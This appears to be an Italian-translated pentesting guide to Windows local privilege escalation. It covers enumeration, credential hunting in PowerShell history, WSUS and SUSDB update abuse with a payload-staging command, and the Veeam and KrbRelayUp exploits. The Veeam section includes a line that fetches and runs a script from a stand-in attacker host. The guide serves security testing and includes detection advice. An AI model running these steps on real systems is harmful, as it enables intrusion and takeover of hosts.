# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Escalationi dei privilegi locali in Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**La mejor herramienta para buscar vectores de escalada de privilegios locales en Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Questa pagina riunisce le metodologie generali per l'escalation dei privilegi in Windows tratte da diverse guide fondamentali.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Il flusso pratico di enumerazione si basa anche su workshop e checklist della community.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Il materiale storico sugli attacchi include la presentazione di DerbyCon sull'escalation dei privilegi in Windows.<sup>[[5]](#references)</sup>

Per una revisione sintetica, consulta la [checklist per l'escalation dei privilegi locali](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Teoria iniziale su Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Token di accesso

**Se non sai cosa sono i token di accesso di Windows, leggi la pagina seguente prima di continuare:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL: DACL/SACL/ACE

**Per ulteriori informazioni sulle ACL (DACL/SACL/ACE), consulta la pagina seguente:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Livelli di integrità

**Se non sai cosa sono i livelli di integrità in Windows, leggi la pagina seguente prima di continuare:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Controlli di sicurezza di Windows

In Windows, diverse funzionalità possono **impedirti di enumerare il sistema**, eseguire file eseguibili o persino **rilevare le tue attività**. Prima di iniziare l'enumerazione per l'escalation dei privilegi, dovresti **leggere** la **pagina** seguente ed **enumerare** tutti questi **meccanismi di** **difesa** :


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

L'accesso fisico può anche consentire di trasformare una modifica offline della NVRAM UEFI in una catena che sfrutta il DMA pre-avvio e modifica la memoria `SYSTEM` di Windows:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Protezione amministratore / elevazione silenziosa di UIAccess

I processi UIAccess avviati tramite `RAiLaunchAdminProcess` possono essere sfruttati per raggiungere un livello di integrità elevato senza prompt, aggirando i controlli del percorso sicuro di AppInfo. Consulta qui la procedura dedicata per aggirare UIAccess/Protezione amministratore:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

La propagazione delle impostazioni del Registro di accessibilità del desktop sicuro può essere sfruttata per scrivere arbitrariamente nel Registro come SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Le versioni recenti di Windows hanno introdotto anche un vettore di escalation dei privilegi locali tramite **SMB su una porta arbitraria** , in cui un'autenticazione NTLM locale con privilegi elevati viene riflessa su una connessione TCP SMB riutilizzata:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informazioni di sistema

Per inventariare il sistema localmente da una sessione PowerShell esistente, consulta [Enumerazione di Windows con .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Questi esempi integrano i controlli seguenti senza avviare eseguibili di enumerazione separati.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumerazione delle informazioni sulla versione

Verifica se la versione di Windows presenta vulnerabilità note (controlla anche le patch installate).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Exploits per versione

Questo [sito](https://msrc.microsoft.com/update-guide/vulnerability) è utile per cercare informazioni dettagliate sulle vulnerabilità di sicurezza Microsoft. Questo database contiene più di 4.700 vulnerabilità di sicurezza, a dimostrazione dell'**ampia superficie di attacco** esposta da un ambiente Windows.

**Sul sistema**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas include watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — rileva la build del sistema operativo, gli aggiornamenti installati e i possibili advisory pertinenti; verifica il prodotto esatto e gli aggiornamenti che sostituiscono quelli precedenti prima di considerare applicabile un risultato.

Per un exploit locale specifico per versione, controlla l'**architettura del processo in esecuzione** oltre a quella del sistema operativo. Su Windows a 64 bit, un processo a 32 bit è soggetto al [reindirizzamento del file system WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` di solito corrisponde alla directory di sistema a 32 bit, mentre `%windir%\Sysnative` consente a quel processo di accedere alla directory di sistema nativa. L'alias non è disponibile per un processo a 64 bit. Una build del sistema operativo o un possibile aggiornamento KB mancante non dimostrano che la vulnerabilità sia sfruttabile; confronta la build in esecuzione, gli aggiornamenti installati o quelli che li sostituiscono, l'architettura del processo, e i prerequisiti dell'exploit con il [bollettino di sicurezza Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) relativo al problema specifico.

Per un esempio di corruzione della memoria di un servizio, consulta gli [offset dell'anello di memoria condivisa MIDI controllati dal client](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Gli offset dello stack pubblicati si applicano solo alla build testata; ottenere `LOCAL SERVICE` è distinto dal successivo passaggio [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) per ottenere `SYSTEM`.<sup>[[44]](#references)</sup>

**In locale con le informazioni di sistema**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Repository GitHub di exploit:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Ambiente

Sono state salvate credenziali o informazioni utili nelle variabili d'ambiente?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Cronologia di PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Un [profilo di PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) scrivibile è un possibile punto di esecuzione all'avvio distinto; prima di considerarlo un'escalation, verifica che un utente con privilegi maggiori carichi effettivamente quel profilo.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>File di trascrizione di PowerShell

Scopri come attivare questa funzionalità in [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` è solo un esempio. I criteri di [trascrizione di PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) scrivono normalmente nella cartella Documenti di ciascun utente, ma un'impostazione `OutputDirectory` o `Start-Transcript -OutputDirectory` può reindirizzare i file a una cartella condivisa o nascosta. Prima di esaminare una trascrizione, controlla il percorso di output effettivo e le ACL del file: potrebbe contenere argomenti e output dei comandi, comprese credenziali. Una trascrizione leggibile è un indizio solo quando il suo contenuto rivela un’identità con privilegi superiori utilizzabile e tale identità può accedere nel contesto pertinente.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Registrazione dei moduli di PowerShell

Vengono registrati i dettagli delle esecuzioni delle pipeline di PowerShell, inclusi i comandi eseguiti, le invocazioni dei comandi e parti degli script. Tuttavia, è possibile che non vengano acquisiti tutti i dettagli dell’esecuzione e i risultati dell’output.

Per abilitarla, segui le istruzioni nella sezione "File di trascrizione" della documentazione, scegliendo **"Registrazione dei moduli"** invece di **"Trascrizione di PowerShell"**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Per visualizzare gli ultimi 15 eventi dei log di PowerShell, puoi eseguire:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Registrazione dei blocchi di script**

Viene acquisito un registro completo delle attività e dell’intero contenuto dell’esecuzione dello script, assicurando che ogni blocco di codice venga documentato durante l’esecuzione. Questo processo conserva una traccia di controllo completa di ogni attività, utile per le analisi forensi e per analizzare i comportamenti dannosi. Documentando tutte le attività al momento dell’esecuzione, vengono forniti approfondimenti dettagliati sul processo.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Gli eventi di registrazione relativi ai blocchi di script si trovano nel Visualizzatore eventi di Windows nel percorso: **Registri applicazioni e servizi > Microsoft > Windows > PowerShell > Operativo**.\
Per visualizzare gli ultimi 20 eventi, puoi usare:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Impostazioni Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Unità

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Le indicazioni precedenti riassumevano il rischio nel modo seguente:

È possibile compromettere il sistema se gli aggiornamenti non vengono richiesti tramite http**S** , bensì tramite http.

Un endpoint WSUS HTTP è un indizio da approfondire per valutare l’intercettazione dei metadati degli aggiornamenti. Lo sfruttamento dipende anche dal fatto che il client utilizzi quel server WSUS, che un attaccante possa intercettarne o controllarne il traffico e dai criteri di attendibilità e installazione degli aggiornamenti del client. Il solo URL non dimostra che sia possibile eseguire codice. [Microsoft consiglia TLS per i metadati WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Per prima cosa, verifica se la rete utilizza un aggiornamento WSUS non SSL eseguendo il comando seguente in cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Oppure il comando seguente in PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Se ricevi una risposta come una delle seguenti:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

E se `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` o `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` è uguale a `1`.

L’indicazione originale sull’applicabilità era:

Allora **è sfruttabile.** Se l’ultimo valore del registro è uguale a 0, la voce WSUS verrà ignorata.

Quando `UseWUServer` è `1`, Windows Update usa il servizio intranet configurato. Questo conferma un prerequisito per il percorso di intercettazione HTTP, ma non dimostra che siano possibili l’intercettazione, l’accettazione di aggiornamenti malevoli o un’installazione con privilegi elevati. Quando è `0`, questo specifico endpoint WSUS configurato non viene selezionato da tale criterio.

Per sfruttare queste vulnerabilità si possono usare strumenti come: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus): si tratta di script di exploit armati MiTM per iniettare aggiornamenti «falsi» nel traffico WSUS non SSL.

Leggi la ricerca qui:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Leggi qui il report completo**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
In sostanza, questo è il difetto sfruttato da questo bug:

> Se possiamo modificare il proxy dell’utente locale e Windows Update utilizza il proxy configurato nelle impostazioni di Internet Explorer, abbiamo quindi la possibilità di eseguire [PyWSUS](https://github.com/GoSecure/pywsus) localmente per intercettare il nostro traffico ed eseguire codice sul nostro dispositivo con i privilegi di un utente elevato.
>
> Inoltre, poiché il servizio WSUS usa le impostazioni dell’utente corrente, utilizza anche il relativo archivio certificati. Se generiamo un certificato autofirmato per il nome host WSUS e lo aggiungiamo all’archivio certificati dell’utente corrente, potremo intercettare il traffico WSUS sia HTTP che HTTPS. WSUS non usa meccanismi simili a HSTS per implementare una convalida del certificato basata sul modello trust-on-first-use. Se il certificato presentato è considerato attendibile dall’utente e ha il nome host corretto, il servizio lo accetterà.

Puoi sfruttare questa vulnerabilità con lo strumento [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (una volta reso disponibile).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Aggiornamenti WSUS controllati dall’amministratore

Esiste un percorso distinto quando l’identità corrente può **pubblicare e approvare** aggiornamenti su un server WSUS. Verifica l’appartenenza effettiva al gruppo `WSUS Administrators` del server e le eventuali autorizzazioni WSUS delegate, quindi individua il gruppo di computer client che riceverebbe un aggiornamento approvato. [Microsoft richiede privilegi di amministratore WSUS per approvare gli aggiornamenti](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), e [documenta il rapporto di attendibilità per la pubblicazione](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): i client devono considerare attendibile il certificato di firma usato per i contenuti pubblicati localmente. Prima di considerare questo un percorso di escalation, verifica che l’aggiornamento candidato sia firmato e accettato, applicabile al bersaglio e installato in un contesto con privilegi più elevati. Un valore HTTP di `WUServer` o il solo nome di un gruppo non dimostra che tali condizioni siano soddisfatte.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Abuso degli aggiornamenti personalizzati di SUSDB: payload non firmati tramite `.txt`/`.esd`

Si tratta di una violazione di un diverso confine di attendibilità rispetto all’intercettazione di una connessione WSUS HTTP: il prerequisito è avere accesso sufficiente alle **stored procedure del database WSUS (`SUSDB`)** per pubblicare e approvare un aggiornamento personalizzato. Un possibile percorso di accesso consiste nell’inoltrare l’account computer di un server WSUS upstream a un server MSSQL separato che ospita `SUSDB`; il prerequisito esatto dipende dalla distribuzione, quindi, prima di tutto, elenca le autorizzazioni `EXECUTE` invece di presumere che siano necessari i privilegi di amministratore SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Per il percorso di attacco distinto che inoltra l'autenticazione dei client WSUS da HTTP/8530 a LDAP, SMB o AD CS, vedi [Abuso di WSUS HTTP per il relay NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Verificare i diritti di relay al database esterno e sulle procedure

Negli ambienti in cui WSUS usa un SQL Server esterno, verifica innanzitutto se l'account del server WSUS può autenticarsi al database e se il relay NTLM raggiunge quel listener. Il ruolo SQL del server potrebbe consentire di eseguire procedure di pubblicazione degli aggiornamenti anche quando le scritture dirette nelle tabelle sono negate; un `UPDATE` non riuscito su `SUSDB` non dimostra che la pubblicazione sia bloccata. Prima di tentare un aggiornamento personalizzato, controlla l'identità effettiva, l'appartenenza ai ruoli e le autorizzazioni sulle procedure in una sessione SQL autorizzata.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Le definizioni delle procedure attive e il file `SoftwareDistributionPackage.xsd` installato sono utili per ricostruire metadati di aggiornamento validi. Un bundle padre e un payload figlio richiedono ciascuno `UpdateIdentity` (tipo di frammento `1`), `LocalizedProperties` (`4`) e `ExtendedProperties` (`2`); registra l'ID di revisione locale restituito da ogni chiamata a `spImportUpdate` e mantieni coerenti la relazione del bundle, i digest, le dimensioni, l'URL del contenuto e la revisione. Si tratta di un flusso di pubblicazione con stato: il successo di una singola chiamata a una stored procedure non dimostra l'esecuzione lato client.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Creare, indirizzare e approvare l'aggiornamento

Il flusso di lavoro degli aggiornamenti personalizzati usa le procedure legittime di WSUS come API di pubblicazione con privilegi limitati. Le transizioni di stato importanti sono:<sup>[[38]](#references)</sup>

| Fase | Stored procedure pertinenti |
| --- | --- |
| Importare i metadati dell'aggiornamento | `spImportUpdate` |
| Archiviare i frammenti XML dei prerequisiti, delle proprietà localizzate e delle proprietà estese | `spSaveXMLFragment` |
| Associare il digest del contenuto al relativo URL controllato dall'attaccante | `spSetBatchURL` |
| Elencare/creare un gruppo di computer e aggiungervi il client | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Approvare l'installazione per quel gruppo | `spDeployUpdate` con `@actionID = 0` e `@isAssigned = 1` |

Il nome del file, i digest, le dimensioni e il gestore `CommandLineInstallation` devono essere coerenti nei metadati e nei frammenti importati. Dopo aver assegnato l'URL del contenuto e il gruppo di destinazione, l'approvazione finale è simile alla seguente; usa identificatori nuovi per l'aggiornamento, il gruppo e la distribuzione, anziché riutilizzare i GUID dell'esempio.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Elusione della firma tramite estensione

Normalmente WSUS rifiuta contenuti eseguibili arbitrari non firmati. Tuttavia, in `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` il percorso .NET `VerifyFile` imposta su false il flag di controllo del certificato quando il nome del file fornito termina con `.txt` o `.esd`; `CheckCertificateSignature` viene quindi ignorato senza prima verificare che i byte siano testo o un'immagine ESD legittima. Di conseguenza, un PE invariato denominato, ad esempio, `payload.exe.txt` può superare la verifica del contenuto e in seguito essere avviato dal gestore di installazione da riga di comando dell'aggiornamento. Si tratta di un bug di confusione tra criteri e tipi, non di falsificazione di firme.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Staging e automazione compatibili con BITS

La chiamata a `spDeployUpdate` fa sì che WSUS scarichi il contenuto registrato. L'origine deve soddisfare le aspettative HTTP di BITS: un URL raggiungibile non è sufficiente, perché il trasferimento usa una sequenza iniziale `HEAD`/`GET` e richieste di intervalli di byte. Un server senza supporto per Range genera l'`EventId=364` di sincronizzazione WSUS, che indica che BITS richiede l'intestazione di protocollo Range.<sup>[[39]](#references)</sup>

Il PoC di ricerca [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) genera l'SQL necessario per la catena di importazione/frammento/URL/gruppo/distribuzione, include un client MSSQL modificato per eseguirlo e fornisce `BitsWebServer.py` per lo staging dei contenuti. Un comando minimo per un laboratorio autorizzato è:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Esecuzione non presidiata e persistenza tramite tentativi

L'interazione lato client dipende dai criteri. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, l'opzione `4 - Auto download and schedule install`, fa sì che un aggiornamento approvato venga scaricato e installato secondo la pianificazione configurata, senza che l'utente debba selezionarlo manualmente. Durante i test, un payload il cui aggiornamento era rimasto non riuscito/incompleto è stato riproposto immediatamente dopo la chiusura del processo di callback, quindi i tentativi possono trasformarsi in una persistenza di esecuzione ricorrente; è un comportamento rumoroso, perché il client mostra uno stato di aggiornamento non riuscito.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Spunti per il rilevamento e il rafforzamento delle difese

Spunti utili lato server e lato client per questa catena:<sup>[[39]](#references)</sup>

- Verificare in `SUSDB` l'esecuzione di `spCreateTargetGroup`, `spSetBatchURL` e `spDeployUpdate`; esaminare i nuovi gruppi di destinazione, le origini di contenuti esterne, i payload di aggiornamento `.txt`/`.esd` e le distribuzioni effettuate da entità non previste (in particolare account non computer).
- Esaminare `C:\Program Files\Update Services\LogFiles` per trovare `ContentSyncAgent`, `FileVerified`, `FileVerficationFailed` (con l'errore ortografico) ed `EventId=364`; correlare la verifica all'estensione del payload e alla firma dei contenuti, anziché fidarsi del suffisso.
- Cercare installazioni di Windows Update che continuano a non riuscire e vengono ritentate, nonché l'esecuzione di PE o attività di rete/processi figli inattese associate a contenuti con nomi `.txt` o `.esd`.
- Se supportato, richiedere la Protezione estesa per l'autenticazione sul servizio database e limitare l'accesso di rete al database al server WSUS e ai sistemi amministrativi autorizzati. Ridurre al minimo e verificare i diritti `EXECUTE` sulle procedure di aggiornamento personalizzate.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Aggiornatori automatici di terze parti e IPC degli agenti (escalation dei privilegi locale)

Molti agenti aziendali espongono un'interfaccia IPC su localhost e un canale di aggiornamento con privilegi elevati. Se è possibile forzare la registrazione verso un server controllato da un aggressore e l'aggiornatore si fida di una CA radice fraudolenta o esegue controlli deboli sul firmatario, un utente locale può fornire un MSI malevolo che il servizio SYSTEM installerà. Consulta qui una tecnica generalizzata (basata sulla catena stAgentSvc di Netskope – CVE-2025-0309):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM tramite TCP 9401)

La descrizione originale specifica per versione e la nota di ricognizione erano:

Veeam B&R < `11.0.1.1261` espone un servizio localhost su **TCP/9401** che elabora messaggi controllati da un utente malintenzionato, consentendo l'esecuzione di comandi arbitrari come **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Ricognizione**: verifica il listener e la versione, ad esempio con `netstat -ano | findstr 9401` e `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication e Cloud Connect usano un servizio di backup principale su **TCP/9401 per impostazione predefinita**. [L'avviso di Veeam](https://www.veeam.com/kb4424) descrive la divulgazione non autenticata di credenziali crittografate del database di configurazione all'interno del perimetro della rete di backup; un PoC pubblico separato dimostra un percorso di esecuzione di comandi come **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Il servizio potrebbe essere associato a un indirizzo diverso da localhost, quindi controlla l'indirizzo effettivo e il PID.

- **Ricognizione**: verifica che TCP/9401 appartenga a `Veeam.Backup.Service.exe`, quindi esamina il prodotto installato e i metadati delle patch. `netstat -ano | findstr 9401` e `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` sono indizi, non una verifica completa delle patch.
- **Versioni minime corrette**: Veeam indica **11a build 11.0.1.1261 P20230227** e **12 build 12.0.0.1420 P20230223** come prime versioni corrette; le versioni precedenti sono vulnerabili. La sola versione del file a quattro componenti non consente di distinguere una build di base non corretta da una patch successiva applicata agli stessi numeri di build. Verifica l'identificatore della patch nella [cronologia delle build del fornitore](https://www.veeam.com/kb2680) prima di considerare corretta una build di confine.
- **Exploit**: colloca un PoC come `VeeamHax.exe` insieme alle DLL Veeam richieste nella stessa directory, quindi attiva un payload SYSTEM tramite il socket locale:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Il servizio esegue il comando come SYSTEM.

Il PoC citato dimostra l'esecuzione di comandi come SYSTEM quando sono soddisfatti i prerequisiti aggiuntivi; l'avviso del fornitore descrive il problema di divulgazione delle credenziali.

## KrbRelayUp

La descrizione originale dell'ambiente predefinito era:

Esiste una vulnerabilità di **escalation dei privilegi locale** negli ambienti Windows **di dominio** in condizioni specifiche. Tali condizioni includono ambienti in cui **la firma LDAP non è applicata,** gli utenti dispongono di diritti autonomi che consentono loro di configurare la **delega vincolata basata sulle risorse (RBCD),** e gli utenti possono creare computer nel dominio. È importante notare che questi **requisiti** sono soddisfatti con le **impostazioni predefinite**.

Un relay Kerberos locale può passare da un accesso con privilegi inferiori a una scrittura privilegiata nella directory quando un server COM idoneo esegue l'autenticazione e l'entità inoltrata dispone di diritti sull'oggetto di destinazione. [La documentazione di KrbRelay](https://github.com/cube0x0/KrbRelay) descrive sia le scritture LDAP RBCD sia quelle su `msDS-KeyCredentialLink` (credenziali shadow); KrbRelayUp automatizza alcuni di questi percorsi. Una catena RBCD richiede diritti di delega e sull'oggetto di destinazione pertinenti, mentre una catena basata su credenziali shadow richiede diritti di scrittura delle credenziali chiave e un KDC che supporti il percorso di autenticazione tramite certificato. Nessuno dei due percorsi è possibile per il solo fatto di appartenere al dominio.

Verifica i criteri effettivi del DC per la [firma LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) e il [channel binding LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), l'ACL dell'oggetto dell'identità inoltrata e i livelli di autenticazione e rappresentazione della classe COM selezionata. Il tipo di accesso e il contesto delle credenziali del chiamante sono importanti: una sessione WinRM può comportarsi diversamente da un accesso interattivo o con nuove credenziali. Anche il firewall, l’instradamento OXID e gli aggiornamenti installati possono modificare il risultato. Considera una policy permissiva o un ACL corrispondente come elementi da sottoporre a revisione; l’enumerazione passiva non dovrebbe attivare coercizione COM, autenticazione relay o scritture nella directory. Una credenziale shadow dell’account computer può consentire di ottenere un ticket macchina e, solo se l’account dispone dei diritti di replica della directory necessari, di seguire un percorso DCSync distinto.

Trova l’**exploit in** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

